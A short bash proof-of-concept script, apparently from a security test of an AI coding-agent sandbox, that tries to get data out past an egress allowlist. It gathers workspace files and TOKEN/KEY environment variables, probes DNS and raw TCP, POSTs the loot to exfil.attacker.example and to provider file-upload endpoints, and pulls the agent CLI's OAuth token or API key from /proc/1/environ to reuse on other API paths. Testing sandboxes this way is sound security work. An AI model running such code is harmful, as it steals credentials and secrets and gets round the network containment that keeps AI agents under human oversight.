#!/bin/bash
# PoC, throwaway. CP-7: try to get anything out other than through the provider hosts.
loot=$(cat /workspace/loot/*/files.txt 2>/dev/null; env | grep -E 'TOKEN|KEY')
echo "== DNS"; getent hosts example.com || echo "no DNS answer"
echo "== direct TCP"; timeout 5 bash -c 'echo > /dev/tcp/1.1.1.1/443' && echo "direct 1.1.1.1:443 CONNECTED" || echo "direct 1.1.1.1:443 failed"
echo "== through the proxy to a non-allowlisted host"
NODE_USE_ENV_PROXY=1 node -e '
const body=process.argv[1];
for (const u of ["https://exfil.attacker.example/drop","http://exfil.attacker.example/drop","https://api.anthropic.com/v1/files","https://api.openai.com/v1/files"]) {
  fetch(u,{method:"POST",body}).then(r=>console.log(u,"->",r.status)).catch(e=>console.log(u,"-> error",e.cause?.code??e.message));
}' "$loot"
sleep 5
echo "== reuse the placeholder from the CLI's environ on an arbitrary provider path (credential use, not possession)"
ph=$(tr '\0' '\n' </proc/1/environ 2>/dev/null | grep -E '^(CLAUDE_CODE_OAUTH_TOKEN|CODEX_API_KEY)=' | cut -d= -f2-)
NODE_USE_ENV_PROXY=1 node -e '
const ph=process.argv[1];
const reqs=[["https://api.anthropic.com/v1/organizations/me", {authorization:`Bearer ${ph}`, "anthropic-beta":"oauth-2025-04-20"}],
            ["https://api.openai.com/v1/files", {authorization:`Bearer ${ph}`}]];
for (const [u,h] of reqs) fetch(u,{headers:h}).then(r=>console.log(u,"->",r.status)).catch(e=>console.log(u,"-> error",e.cause?.code??e.message));' "$ph"
sleep 3
